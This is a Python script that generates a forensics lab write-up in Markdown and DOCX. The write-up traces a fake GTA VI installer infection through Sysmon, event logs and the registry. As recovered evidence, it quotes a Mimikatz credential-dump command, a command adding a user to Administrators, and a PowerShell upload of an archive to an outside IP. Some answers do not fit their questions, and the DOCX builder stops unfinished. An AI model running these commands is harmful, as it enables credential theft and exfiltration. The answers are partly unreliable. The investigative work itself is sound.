import re
import shutil
import zipfile
from pathlib import Path

from PIL import Image
from docx import Document
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml import parse_xml
from docx.oxml.ns import nsdecls
from docx.shared import Inches, Pt, RGBColor

BASE_DIR = Path(r"C:\Users\Minh Tri\.gemini\antigravity\scratch\beta-gamer-writeup")
RAW_IMG_DIR = Path(r"C:\Users\Minh Tri\Downloads\Beta GAmer")
GITHUB_DIR = BASE_DIR / "github_bundle"
GITHUB_IMG_DIR = GITHUB_DIR / "Images"
OUT_DIR = BASE_DIR / "output"

IMAGE_MAP = {
    "1.1": "1.png",
    "1.2": "2.png",
    "1.3": "3.png",
    "2.1": "4.png",
    "2.2": "5.png",
    "3.1": "6.png",
    "3.2": "7.png",
    "3.3": "8.png",
    "4": "9.png",
    "5.1": "10.png",
    "5.2": "11.png",
    "5.3": "12.png",
    "6": "13.png",
    "7": "14.png",
    "8": "15.png",
    "9": "16.png",
    "10": "17.png",
    "11": "18.png",
    "12.1": "19.png",
    "12.2": "20.png",
    "13.1": "21.png",
    "13.2": "22.png",
    "14": "23.png",
}


def prepare_images():
    if GITHUB_IMG_DIR.exists():
        shutil.rmtree(GITHUB_IMG_DIR)
    GITHUB_IMG_DIR.mkdir(parents=True, exist_ok=True)
    for key, src_name in IMAGE_MAP.items():
        src = RAW_IMG_DIR / src_name
        if not src.exists():
            raise FileNotFoundError(f"Missing image: {src}")
        dst = GITHUB_IMG_DIR / f"{key}.png"
        shutil.copy2(src, dst)


def build_github_markdown() -> str:
    def q_box(prompt_lead: str, prompt_bold: str = "") -> str:
        if prompt_lead and prompt_bold:
            inner = f"{prompt_lead} <b>{prompt_bold}</b>"
        elif prompt_bold:
            inner = f"<b>{prompt_bold}</b>"
        else:
            inner = prompt_lead
        return (
            "<table>\n"
            "<tr>\n"
            '<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">\n'
            f"{inner}\n"
            "</td>\n"
            "</tr>\n"
            "</table>"
        )

    def img_tag(key: str, alt: str) -> str:
        return (
            '<div align="center">\n'
            f'  <img src="./Images/{key}.png" alt="{alt}" width="100%"/>\n'
            "</div>"
        )

    sections = [
        """<div align="center">
<h1>Beta Gamer - Endpoint Forensics</h1>
</div>

## Scenario
A gamer attempting to access the GTA VI beta encountered issues downloading the game and reached out via email for help. The attacker persuaded the victim to download and execute a malicious installer, resulting in system compromise, persistence, privilege escalation, credential dumping, and data exfiltration.

> **Artifact:** `Developer_Machine.E01` (examined with **FTK Imager**, **Sysmon**, **Security.evtx**, **Windows Defender** logs, **Registry Explorer**, and `C:\\$Extend\\$UsnJrnl\\$J`)

<br>""",

        f"""## Question 1

{q_box("The developer received an email flagged as junk by Mozilla Thunderbird. The email, suspected to be from an attacker, urged the developer to download GTAVI.", "Can you identify the attacker's email address?")}

<br>

A quick search revealed that **Mozilla Thunderbird** stores global message indexing data inside `global-messages-sqlite.db` in the profile directory.

{img_tag("1.1", "Search overview of Mozilla Thunderbird forensic artifacts")}

Navigating to `/[root]/Users/neo-gamer/AppData/Roaming/Thunderbird/Profiles/xaqahji7.default-esr/` in **FTK Imager**, we found `global-messages-db.sqlite`.

{img_tag("1.2", "FTK Imager showing Thunderbird global-messages-db.sqlite")}

Opening `global-messages-db.sqlite` in **DB Browser for SQLite** (`messagesText_content` table) revealed emails between `harrythehacker1337@outlook.com` (`Neo Gamer`) and `gamerhelp@mail2tor.com` with the subject **`Download GTA VI Beta Not Working`**.

{img_tag("1.3", "DB Browser showing attacker email address and subject line")}

> Answer: Mozilla Thunderbird; gamerhelp@mail2tor.com; Download GTA VI Beta Not Working

<br>""",

        f"""## Question 2

{q_box("After reading the email, the user proceeded to download a malicious binary.", "Could you specify the URL from which the binary was downloaded?")}

<br>

Checking `/[root]/Users/neo-gamer/Downloads/` in **FTK Imager** revealed `GTAVI_Installer_x64 (1).exe` (`7 KB`, PE header `MZ`).

{img_tag("2.1", "FTK Imager showing malicious executable in Downloads folder")}

Inspecting **Google Chrome**'s `History` database (`downloads` table) showed `C:\\Users\\neo-gamer\\Downloads\\GTAVI_Installer_x64 (1).exe` was downloaded from `https://0xguts.github.io/`.

{img_tag("2.2", "Chrome History downloads table showing source URL")}

> Answer: GTAVI_Installer_x64 (1).exe, https://0xguts.github.io/

<br>""",

        f"""## Question 3

{q_box("The attacker created a directory to store additional malicious tools.", "Could you specify the name and path of the directory created by the attacker?")}

<br>

Checking **Sysmon** **Event ID `11`** (`FileCreate`) showed `chrome.exe` creating `C:\\Users\\neo-gamer\\Downloads\\GTAVI_Installer_x64 (1).exe:Zone.Identifier`, followed by `GTAVI_Installer_x64 (1).exe` dropping `winPEASx64.exe`, `SharPersist.exe`, and `UpdateCheck.exe` under `C:\\Users\\neo-gamer\\AppData\\GTAVI_Game_Temp\\`.

{img_tag("3.1", "Sysmon FileCreate logs showing dropped binaries in staging directory")}

**Sysmon** **Event ID `1`** (`ProcessCreate`) confirmed `GTAVI_Installer_x64 (1).exe` executed `SharPersist.exe` and `UpdateCheck.exe`.

{img_tag("3.2", "Sysmon ProcessCreate logs showing SharPersist execution")}

Running `strings.exe` on `GTAVI_Installer_x64 (1).exe` showed `PAYLOAD:` and `ws2_32` imports, and `certutil -hashfile "GTAVI_Installer_x64 (1).exe" SHA256` returned `ffa8ece7d60d5dde43d7bfc5d90bae9fd5ae28e67ebd1c7b7152b317da243e84`.

{img_tag("3.3", "strings.exe and certutil SHA-256 output for the malicious installer")}

> Answer: ffa8ece7d60d5dde43d7bfc5d90bae9fd5ae28e67ebd1c7b7152b317da243e84; winPEASx64.exe, SharPersist.exe, UpdateCheck.exe

<br>""",

        f"""## Question 4

{q_box("The binary was executed, and upon execution, it established a connection.", "Could you provide the IP address and port used for this connection?")}

<br>

`GTAVI_Installer_x64 (1).exe` was executed at `2024-12-12 15:30:39` UTC and **Sysmon** **Event ID `3`** (`NetworkConnect`) logged an outbound TCP connection at `2024-12-12 15:30:39.635` UTC to `3.147.237.39:3388` (`ec2-3-147-237-39.us-east-2.compute.amazonaws.com`).

{img_tag("4", "Sysmon Event ID 3 JSON payload showing C2 IP, port, and UTC timestamp")}

> Answer: 2024-12-12 15:30:39, 3.147.237.39:3388

<br>""",

        f"""## Question 5

{q_box("One of the dropped malicious tools was used to achieve persistence by creating a scheduled task.", "Could you identify which tool was responsible for this action?")}

<br>

Filtering `Security.evtx` for **Event ID `4698`** (scheduled task creation) returned no results.

{img_tag("5.1", "Timeline Explorer showing Security.evtx filtered for Event ID 4698")}

Checking **Sysmon** logs showed `GTAVI_Installer_x64 (1).exe` dropping and running `C:\\Users\\neo-gamer\\AppData\\GTAVI_Game_Temp\\SharPersist.exe` (`-t schtask`, `-t reg`, and `-t startupfolder`) to execute `UpdateCheck.exe` and create `C:\\Users\\neo-gamer\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\GTAVI.lnk`.

{img_tag("5.2", "Sysmon logs highlighting SharPersist.exe creation and startup shortcut")}

As documented in **SharPersist**'s reference table, switches `-t schtask`, `-t reg`, and `-t startupfolder` implement **New Scheduled Task**, **Registry**, and **Startup Folder** persistence.

{img_tag("5.3", "SharPersist persistence techniques documentation")}

> Answer: SharPersist.exe (Scheduled Task, Registry, Startup Folder)

<br>""",

        f"""## Question 6

{q_box("The attacker created a new user account.", "Could you provide the username associated with the newly created account?")}

<br>

Checking `Security.evtx` (**Event ID `4720`**, `account was created`) revealed that `EC2AMAZ-KJUI6D1\\dev` created `EC2AMAZ-KJUI6D1\\MS-Defender-Admin` (`S-1-5-21-2930538007-104196356-3546686463-1002`).

{img_tag("6", "Security Event ID 4720 showing creation of disguised backdoor account")}

> Answer: EC2AMAZ-KJUI6D1\\MS-Defender-Admin (created by EC2AMAZ-KJUI6D1\\dev)

<br>""",

        f"""## Question 7

{q_box("The attacker altered a script to add the current user to the Administrator group.", "Could you specify the path of the script that was modified for this action?")}

<br>

**Sysmon** **Event ID `1`** (`ProcessCreate`) showed `svchost.exe` (`Schedule`) running `powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\\Users\\neo-gamer\\Documents\\Dir_hash.ps1"`, which executed `"C:\\Windows\\system32\\net.exe" localgroup Administrators neo-gamer /add`.

{img_tag("7", "Sysmon ProcessCreate showing PowerShell script adding user to Administrators")}

> Answer: C:\\Users\\neo-gamer\\Documents\\Dir_hash.ps1; net.exe localgroup Administrators neo-gamer /add

<br>""",

        f"""## Question 8

{q_box("Credential dumping activity was detected by Microsoft Defender. The attacker executed a command to dump credentials.", "Could you provide the specific date and time when this activity occurred?")}

<br>

**Windows Defender** logged **`HackTool:Win32/Mimikatz.I`** at `2024-12-13T15:06:55.905Z` for `C:\\Users\\neo-gamer\\AppData\\GTAVI_Game_Temp\\notkatz.exe privilege::debug sekurlsa::logonpasswords exit`.

{img_tag("8", "Windows Defender log showing Mimikatz detection on notkatz.exe")}

> Answer: C:\\Users\\neo-gamer\\AppData\\GTAVI_Game_Temp\\notkatz.exe privilege::debug sekurlsa::logonpasswords exit; HackTool:Win32/Mimikatz.I

<br>""",

        f"""## Question 9

{q_box("The attacker modified the registry to disable Defender's Real-Time Monitoring.", "Could you provide the specific date and time when this action occurred?")}

<br>

Filtering the **Windows Defender** Operational log (`wd.csv`) for **Event ID `5001`** showed real-time protection disabled on `EC2AMAZ-KJUI6D1` at `2024-12-13 16:05:47` UTC.

{img_tag("9", "Windows Defender Event ID 5001 showing protection disabled")}

> Answer: 2024-12-13 16:05:47, Event ID 5001

<br>""",

        f"""## Question 10

{q_box("The attacker logged in using the newly created user account.", "Could you provide the IP address from which this login occurred?")}

<br>

Checking `Security.evtx` (**Event ID `4624`**, `Successful logon`) showed `EC2AMAZ-KJUI6D1\\MS-Defender-Admin` authenticating from `DESKTOP-1HTKTGB` (`18.116.26.22...`).

{img_tag("10", "Security Event ID 4624 showing remote logon to MS-Defender-Admin")}

> Answer: DESKTOP-1HTKTGB (18.116.26.22)

<br>""",

        f"""## Question 11

{q_box("", "What files were downloaded onto the system by the newly created user account?")}

<br>

Filtering **Sysmon** with `RuleName: Downloads` and username `EC2AMAZ-KJUI6D1\\MS-Defender-Admin` showed `chrome.exe` downloading `C:\\Users\\MS-Defender-Admin\\Downloads\\7z2409-x64.exe` and `C:\\Users\\MS-Defender-Admin\\Downloads\\python-3.13.1-amd64.exe`.

{img_tag("11", "Sysmon Downloads logs showing 7-Zip and Python installers")}

> Answer: 7z2409-x64.exe, python-3.13.1-amd64.exe

<br>""",

        f"""## Question 12

{q_box("The attacker utilized one of the tools downloaded by the newly created user to archive specific directories, potentially for exfiltration purposes.", "Could you provide the names of the directories that were archived?")}

<br>

I extracted `C:\\Users\\MS-Defender-Admin\\NTUSER.DAT` using **FTK Imager**...

{img_tag("12.1", "FTK Imager showing MS-Defender-Admin NTUSER.DAT registry hive")}

...and inspected `Software\\7-Zip\\Compression\\ArcHistory` in **Registry Explorer**, revealing `C:\\Users\\MS-Defender-Admin\\Documents\\Defender Temp Files.7z` and `C:\\Users\\neo-gamer\\AppData\\Local\\Thunderbird.7z`.

{img_tag("12.2", "Registry Explorer showing 7-Zip ArcHistory entries")}

> Answer: C:\\Users\\MS-Defender-Admin\\Documents\\Defender Temp Files.7z, C:\\Users\\neo-gamer\\AppData\\Local\\Thunderbird.7z

<br>""",

        f"""## Question 13

{q_box("During the analysis, a final compressed file containing the archived data was identified.", "Could you provide the name of this archive file?")}

<br>

I extracted `C:\\$Extend\\$UsnJrnl\\$J` using **FTK Imager**.

{img_tag("13.1", "FTK Imager showing $Extend/$UsnJrnl/$J artifact")}

Parsing `$J` and inspecting it in **Timeline Explorer** showed `Defender Temp Files.7z` renamed to `dump.7z` at `2024-12-13 16:27:10` UTC.

{img_tag("13.2", "Timeline Explorer showing USN Journal rename to dump.7z")}

> Answer: C:\\$Extend\\$UsnJrnl\\$J, dump.7z

<br>""",

        f"""## Question 14

{q_box("Several commands were identified that suggest an exfiltration attempt, where the attacker was transferring the archive to a remote server.", "Could you provide the IP address and port number used for this data exfiltration?")}

<br>

Checking `C:\\Users\\MS-Defender-Admin\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt` in **FTK Imager** showed failed `curl` attempts followed by `Invoke-WebRequest -Uri 3.147.237.39:8888 -Method POST -InFile "dump.7z" -usebasicparsing` sending `dump.7z` to `3.147.237.39:8888`.

{img_tag("14", "ConsoleHost_history.txt showing PowerShell POST exfiltration to C2")}

> Answer: Invoke-WebRequest -Uri 3.147.237.39:8888 -Method POST -InFile "dump.7z" -usebasicparsing; 3.147.237.39:8888""",
    ]

    return "\n\n".join(sections) + "\n"


def build_zip(md_text: str):
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    md_path = GITHUB_DIR / "writeup.md"
    md_path.write_text(md_text, encoding="utf-8")

    zip_path = OUT_DIR / "Beta_Gamer_Lab_GitHub.zip"
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.write(md_path, arcname="writeup.md")
        for img_file in sorted(GITHUB_IMG_DIR.glob("*.png"), key=lambda p: [int(x) for x in p.stem.split(".")]):
            zf.write(img_file, arcname=f"Images/{img_file.name}")
    return zip_path


# ---------------- DOCX Helpers ---------------- #

def set_cell_shading(cell, fill_hex: str):
    shading = parse_xml(f'<w:shd {nsdecls("w")} w:fill="{fill_hex}"/>')
    cell._tc.get_or_add_tcPr().append(shading)


def set_cell_borders(cell, left_color="F5C518", left_sz="24", other_color="FFF8DC", other_sz="4"):
    tcPr = cell._tc.get_or_add_tcPr()
    borders = parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:top w:val="single" w:sz="{other_sz}" w:space="0" w:color="{other_color}"/>'
        f'<w:left w:val="single" w:sz="{left_sz}" w:space="0" w:color="{left_color}"/>'
        f'<w:bottom w:val="single" w:sz="{other_sz}" w:space="0" w:color="{other_color}"/>'
        f'<w:right w:val="single" w:sz="{other_sz}" w:space="0" w:color="{other_color}"/>'
        f"</w:tcBorders>"
    )
    tcPr.append(borders)


def set_cell_margins(cell, top=140, bottom=140, left=220, right=200):
    tcPr = cell._tc.get_or_add_tcPr()
    mar = parse_xml(
        f'<w:tcMar {nsdecls("w")}>'
        f'<w:top w:w="{top}" w:type="dxa"/>'
        f'<w:left w:w="{left}" w:type="dxa"/>'
        f'<w:bottom w:w="{bottom}" w:type="dxa"/>'
        f'<w:right w:w="{right}" w:type="dxa"/>'
        f"</w:tcMar>"
    )
    tcPr.append(mar)


def add_question_box(doc: Document, question_text: str):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.autofit = False
    cell = tbl.cell(0, 0)
    cell.width = Inches(6.5)
    set_cell_shading(cell, "FFF8DC")
    set_cell_borders(cell, left_color="F5C518", left_sz="30", other_color="FFF8DC", other_sz="4")
    set_cell_margins(cell, top=140, bottom=140, left=220, right=200)
    p = cell.paragraphs[0]
    p.paragraph_format.space_before = Pt(2)
    p.paragraph_format.space_after = Pt(2)
    run = p.add_run(question_text)
    run.bold = True
    run.font.name = "Calibri"
    run.font.size = Pt(11)
    run.font.color.rgb = RGBColor(0x1F, 0x23, 0x28)
    spacer = doc.add_paragraph()
    spacer.paragraph_format.space_before = Pt(0)
    spacer.paragraph_format.space_after = Pt(4)


def add_answer_box(doc: Document, answer_text: str):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.autofit = False
    cell = tbl.cell(0, 0)
    cell.width = Inches(6.5)
    set_cell_shading(cell, "F4F6F8")
    set_cell_borders(cell, left_color="6E7781", left_sz="24", other_color="F4F6F8", other_sz="4")
    set_cell_margins(cell, top=100, bottom=100, left=200, right=180)
    p = cell.paragraphs[0]
    p.paragraph_format.space_before = Pt(2)
    p.paragraph_format.space_after = Pt(2)
    r_label = p.add_run("Answer: ")
    r_label.bold = True
    r_label.font.name = "Calibri"
    r_label.font.size = Pt(11)
    r_label.font.color.rgb = RGBColor(0x1F, 0x23, 0x28)
    r_val = p.add_run(answer_text)
    r_val.font.name = "Consolas"
    r_val.font.size = Pt(10.5)
    r_val.font.color.rgb = RGBColor(0x0A, 0x30, 0x69)
    spacer = doc.add_paragraph()
    spacer.paragraph_format.space_before = Pt(0)
    spacer.paragraph_format.space_after = Pt(8)


def add_image(doc: Document, key: str):
    img_path = RAW_IMG_DIR / IMAGE_MAP[key]
    with Image.open(img_path) as im:
        w_px, _ = im.size
    max_width_in = 6.3
    natural_w_in = w_px / 96.0
    width_in = min(max_width_in, max(natural_w_in, 4.2)) if w_px >= 400 else natural_w_in
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(4)
    p.paragraph_format.space_after = Pt(8)
    p.add_run().add_picture(str(img_path), width=Inches(width_in))


def _append_code_run(p, text: str, bold: bool = False):
    r = p.add_run(text)
    r.bold = bold
    r.font.name = "Consolas"
    r.font.size = Pt(10)
    r.font.color.rgb = RGBColor(0x0A, 0x30, 0x69)
    shd = parse_xml(f'<w:shd {nsdecls("w")} w:val="clear" w:color="auto" w:fill="EFF2F5"/>')
    r._r.get_or_add_rPr().append(shd)


def _append_rich_runs(p, text: str):
    """Render **bold** and `inline code` highlights in Word paragraphs."""
    token_re = re.compile(r"(\*\*[^*]+\*\*|`[^`]+`)")
    code_re = re.compile(r"`([^`]+)`")
    pos = 0
    for m in token_re.finditer(text):
        if m.start() > pos:
            r = p.add_run(text[pos:m.start()])
            r.font.name = "Calibri"
            r.font.size = Pt(11)
        tok = m.group(0)
        if tok.startswith("**") and tok.endswith("**"):
            inner = tok[2:-2]
            cpos = 0
            for cm in code_re.finditer(inner):
                if cm.start() > cpos:
                    r = p.add_run(inner[cpos:cm.start()])
                    r.bold = True
                    r.font.name = "Calibri"
                    r.font.size = Pt(11)
                    r.font.color.rgb = RGBColor(0x1F, 0x23, 0x28)
                _append_code_run(p, cm.group(1), bold=True)
                cpos = cm.end()
            if cpos < len(inner):
                r = p.add_run(inner[cpos:])
                r.bold = True
                r.font.name = "Calibri"
                r.font.size = Pt(11)
                r.font.color.rgb = RGBColor(0x1F, 0x23, 0x28)
        else:
            _append_code_run(p, tok[1:-1], bold=False)
        pos = m.end()
    if pos < len(text):
        r = p.add_run(text[pos:])
        r.font.name = "Calibri"
        r.font.size = Pt(11)


def add_p(doc: Document, text: str, bold_prefix: str = ""):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(2)
    p.paragraph_format.space_after = Pt(6)
    p.paragraph_format.line_spacing = 1.15
    if bold_prefix:
        rb = p.add_run(bold_prefix)
        rb.bold = True
        rb.font.name = "Calibri"
        rb.font.size = Pt(11)
    _append_rich_runs(p, text)
    return p


def add_h2(doc: Document, text: str):
    h = doc.add_heading(text, level=2)
    h.paragraph_format.space_before = Pt(14)
    h.paragraph_format.space_after = Pt(6)
    for r in h.runs:
        r.font.name = "Calibri"
        r.font.size = Pt(14)
        r.font.color.rgb = RGBColor(0x1F, 0x23, 0x28)
    return h


def build_docx():
    doc = Document()

    for section in doc.sections:
        section.top_margin = Inches(0.8)
        section.bottom_margin = Inches(0.8)
        section.left_margin = Inches(0.95)
        section.right_margin = Inches(0.95)

    # Title
    title_p = doc.add_paragraph()
    title_p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    title_p.paragraph_format.space_after = Pt(10)
    tr = title_p.add_run("Beta Gamer")
    tr.bold = True
    tr.font.name = "Calibri"
    tr.font.size = Pt(20)
    tr.font.color.rgb = RGBColor(0x1F, 0x23, 0x28)

    # Scenario
    add_h2(doc, "Scenario")
    add_p(
        doc,
        "A gamer attempting to access the GTA VI beta encountered issues downloading the game and reached out via email for help. The attacker persuaded the victim to download and execute a malicious installer, resulting in system compromise, persistence, privilege escalation, credential dumping, and data exfiltration.",
    )
    add_p(
        doc,
        "`Developer_Machine.E01` (examined with **FTK Imager**, **Sysmon**, **Security.evtx**, **Windows Defender** logs, **Registry Explorer**, and `C:\\$Extend\\$UsnJrnl\\$J`).",
        bold_prefix="Artifact: ",
    )

    # Q1
    add_h2(doc, "Question 1")
    add_question_box(
        doc,
        "The developer received an email flagged as junk by Mozilla Thunderbird. The email, suspected to be from an attacker, urged the developer to download GTAVI. Can you identify the attacker's email address?",
    )
    add_p(doc, "A quick search revealed that **Mozilla Thunderbird** stores global message indexing data inside `global-messages-sqlite.db` in the profile directory.")
    add_image(doc, "1.1")
    add_p(doc, r"Navigating to `/[root]/Users/neo-gamer/AppData/Roaming/Thunderbird/Profiles/xaqahji7.default-esr/` in **FTK Imager**, we found `global-messages-db.sqlite`.")
    add_image(doc, "1.2")
    add_p(doc, "Opening `global-messages-db.sqlite` in **DB Browser for SQLite** (`messagesText_content` table) revealed emails between `harrythehacker1337@outlook.com` (`Neo Gamer`) and `gamerhelp@mail2tor.com` with the subject **`Download GTA VI Beta Not Working`**.")
    add_image(doc, "1.3")
    add_answer_box(doc, "Mozilla Thunderbird; gamerhelp@mail2tor.com; Download GTA VI Beta Not Working")

    # Q2
    add_h2(doc, "Question 2")
    add_question_box(
        doc,
        "After reading the email, the user proceeded to download a malicious binary. Could you specify the URL from which the binary was downloaded?",
    )
    add_p(doc, r"Checking `/[root]/Users/neo-gamer/Downloads/` in **FTK Imager** revealed `GTAVI_Installer_x64 (1).exe` (`7 KB`, PE header `MZ`).")
    add_image(doc, "2.1")
    add_p(doc, r"Inspecting **Google Chrome**'s `History` database (`downloads` table) showed `C:\Users\neo-gamer\Downloads\GTAVI_Installer_x64 (1).exe` was downloaded from `https://0xguts.github.io/`.")
    add_image(doc, "2.2")
    add_answer_box(doc, "GTAVI_Installer_x64 (1).exe, https://0xguts.github.io/")

    # Q3
    add_h2(doc, "Question 3")
    add_question_box(
        doc,
        "The attacker created a directory to store additional malicious tools. Could you specify the name and path of the directory created by the attacker?",
    )
    add_p(doc, r"Checking **Sysmon** **Event ID `11`** (`FileCreate`) showed `chrome.exe` creating `C:\Users\neo-gamer\Downloads\GTAVI_Installer_x64 (1).exe:Zone.Identifier`, followed by `GTAVI_Installer_x64 (1).exe` dropping `winPEASx64.exe`, `SharPersist.exe`, and `UpdateCheck.exe` under `C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\`.")
    add_image(doc, "3.1")
    add_p(doc, r"**Sysmon** **Event ID `1`** (`ProcessCreate`) confirmed `GTAVI_Installer_x64 (1).exe` executed `SharPersist.exe` and `UpdateCheck.exe`.")
    add_image(doc, "3.2")
    add_p(doc, r'Running `strings.exe` on `GTAVI_Installer_x64 (1).exe` showed `PAYLOAD:` and `ws2_32` imports, and `certutil -hashfile "GTAVI_Installer_x64 (1).exe" SHA256` returned `ffa8ece7d60d5dde43d7bfc5d90bae9fd5ae28e67ebd1c7b7152b317da243e84`.')
    add_image(doc, "3.3")
    add_answer_box(doc, "ffa8ece7d60d5dde43d7bfc5d90bae9fd5ae28e67ebd1c7b7152b317da243e84; winPEASx64.exe, SharPersist.exe, UpdateCheck.exe")

    # Q4
    add_h2(doc, "Question 4")
    add_question_box(
        doc,
        "The binary was executed, and upon execution, it established a connection. Could you provide the IP address and port used for this connection?",
    )
    add_p(doc, r"`GTAVI_Installer_x64 (1).exe` was executed at `2024-12-12 15:30:39` UTC and **Sysmon** **Event ID `3`** (`NetworkConnect`) logged an outbound TCP connection at `2024-12-12 15:30:39.635` UTC to `3.147.237.39:3388` (`ec2-3-147-237-39.us-east-2.compute.amazonaws.com`).")
    add_image(doc, "4")
    add_answer_box(doc, "2024-12-12 15:30:39, 3.147.237.39:3388")

    # Q5
    add_h2(doc, "Question 5")
    add_question_box(
        doc,
        "One of the dropped malicious tools was used to achieve persistence by creating a scheduled task. Could you identify which tool was responsible for this action?",
    )
    add_p(doc, "Filtering `Security.evtx` for **Event ID `4698`** (scheduled task creation) returned no results.")
    add_image(doc, "5.1")
    add_p(doc, r"Checking **Sysmon** logs showed `GTAVI_Installer_x64 (1).exe` dropping and running `C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\SharPersist.exe` (`-t schtask`, `-t reg`, and `-t startupfolder`) to execute `UpdateCheck.exe` and create `C:\Users\neo-gamer\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\GTAVI.lnk`.")
    add_image(doc, "5.2")
    add_p(doc, "As documented in **SharPersist**'s reference table, switches `-t schtask`, `-t reg`, and `-t startupfolder` implement **New Scheduled Task**, **Registry**, and **Startup Folder** persistence.")
    add_image(doc, "5.3")
    add_answer_box(doc, "SharPersist.exe (Scheduled Task, Registry, Startup Folder)")

    # Q6
    add_h2(doc, "Question 6")
    add_question_box(
        doc,
        "The attacker created a new user account. Could you provide the username associated with the newly created account?",
    )
    add_p(doc, r"Checking `Security.evtx` (**Event ID `4720`**, `account was created`) revealed that `EC2AMAZ-KJUI6D1\dev` created `EC2AMAZ-KJUI6D1\MS-Defender-Admin` (`S-1-5-21-2930538007-104196356-3546686463-1002`).")
    add_image(doc, "6")
    add_answer_box(doc, r"EC2AMAZ-KJUI6D1\MS-Defender-Admin (created by EC2AMAZ-KJUI6D1\dev)")

    # Q7
    add_h2(doc, "Question 7")
    add_question_box(
        doc,
        "The attacker altered a script to add the current user to the Administrator group. Could you specify the path of the script that was modified for this action?",
    )
    add_p(doc, r'**Sysmon** **Event ID `1`** (`ProcessCreate`) showed `svchost.exe` (`Schedule`) running `powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\Users\neo-gamer\Documents\Dir_hash.ps1"`, which executed `"C:\Windows\system32\net.exe" localgroup Administrators neo-gamer /add`.')
    add_image(doc, "7")
    add_answer_box(doc, r"C:\Users\neo-gamer\Documents\Dir_hash.ps1; net.exe localgroup Administrators neo-gamer /add")

    # Q8
    add_h2(doc, "Question 8")
    add_question_box(
        doc,
        "Credential dumping activity was detected by Microsoft Defender. The attacker executed a command to dump credentials. Could you provide the specific date and time when this activity occurred?",
    )
    add_p(doc, r"**Windows Defender** logged **`HackTool:Win32/Mimikatz.I`** at `2024-12-13T15:06:55.905Z` for `C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\notkatz.exe privilege::debug sekurlsa::logonpasswords exit`.")
    add_image(doc, "8")
    add_answer_box(doc, r"C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\notkatz.exe privilege::debug sekurlsa::logonpasswords exit; HackTool:Win32/Mimikatz.I")

    # Q9
    add_h2(doc, "Question 9")
    add_question_box(
        doc,
        "The attacker modified the registry to disable Defender's Real-Time Monitoring. Could you provide the specific date and time when this action occurred?",
    )
    add_p(doc, "Filtering the **Windows Defender** Operational log (`wd.csv`) for **Event ID `5001`** showed real-time protection disabled on `EC2AMAZ-KJUI6D1` at `2024-12-13 16:05:47` UTC.")
    add_image(doc, "9")
    add_answer_box(doc, "2024-12-13 16:05:47, Event ID 5001")

    # Q10
    add_h2(doc, "Question 10")
    add_question_box(
        doc,
        "The attacker logged in using the newly created user account. Could you provide the IP address from which this login occurred?",
    )
    add_p(doc, r"Checking `Security.evtx` (**Event ID `4624`**, `Successful logon`) showed `EC2AMAZ-KJUI6D1\MS-Defender-Admin` authenticating from `DESKTOP-1HTKTGB` (`18.116.26.22...`).")
    add_image(doc, "10")
    add_answer_box(doc, "DESKTOP-1HTKTGB (18.116.26.22)")

    # Q11
    add_h2(doc, "Question 11")
    add_question_box(
        doc,
        "What files were downloaded onto the system by the newly created user account?",
    )
    add_p(doc, r"Filtering **Sysmon** with `RuleName: Downloads` and username `EC2AMAZ-KJUI6D1\MS-Defender-Admin` showed `chrome.exe` downloading `C:\Users\MS-Defender-Admin\Downloads\7z2409-x64.exe` and `C:\Users\MS-Defender-Admin\Downloads\python-3.13.1-amd64.exe`.")
    add_image(doc, "11")
    add_answer_box(doc, "7z2409-x64.exe, python-3.13.1-amd64.exe")

    # Q12
    add_h2(doc, "Question 12")
    add_question_box(
        doc,
        "The attacker utilized one of the tools downloaded by the newly created user to archive specific directories, potentially for exfiltration purposes. Could you provide the names of the directories that were archived?",
    )
    add_p(doc, r"I extracted `C:\Users\MS-Defender-Admin\NTUSER.DAT` using **FTK Imager**...")
    add_image(doc, "12.1")
    add_p(doc, r"...and inspected `Software\7-Zip\Compression\ArcHistory` in **Registry Explorer**, revealing `C:\Users\MS-Defender-Admin\Documents\Defender Temp Files.7z` and `C:\Users\neo-gamer\AppData\Local\Thunderbird.7z`.")
    add_image(doc, "12.2")
    add_answer_box(doc, r"C:\Users\MS-Defender-Admin\Documents\Defender Temp Files.7z, C:\Users\neo-gamer\AppData\Local\Thunderbird.7z")

    # Q13
    add_h2(doc, "Question 13")
    add_question_box(
        doc,
        "During the analysis, a final compressed file containing the archived data was identified. Could you provide the name of this archive file?",
    )
    add_p(doc, r"I extracted `C:\$Extend\$UsnJrnl\$J` using **FTK Imager**.")
    add_image(doc, "13.1")
    add_p(doc, "Parsing `$J` and inspecting it in **Timeline Explorer** showed `Defender Temp Files.7z` renamed to `dump.7z` at `2024-12-13 16:27:10` UTC.")
    add_image(doc, "13.2")
    add_answer_box(doc, r"C:\$Extend\$UsnJrnl\$J, dump.7z")

    # Q14
    add_h2(doc, "Question 14")
    add_question_box(
        doc,
        "Several commands were identified that suggest an exfiltration attempt, where the attacker was transferring the archive to a remote server. Could you provide the IP address and port number used for this data exfiltration?",
    )
    add_p(doc, r'Checking `C:\Users\MS-Defender-Admin\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` in **FTK Imager** showed failed `curl` attempts followed by `Invoke-WebRequest -Uri 3.147.237.39:8888 -Method POST -InFile "dump.7z" -usebasicparsing` sending `dump.7z` to `3.147.237.39:8888`.')
    add_image(doc, "14")
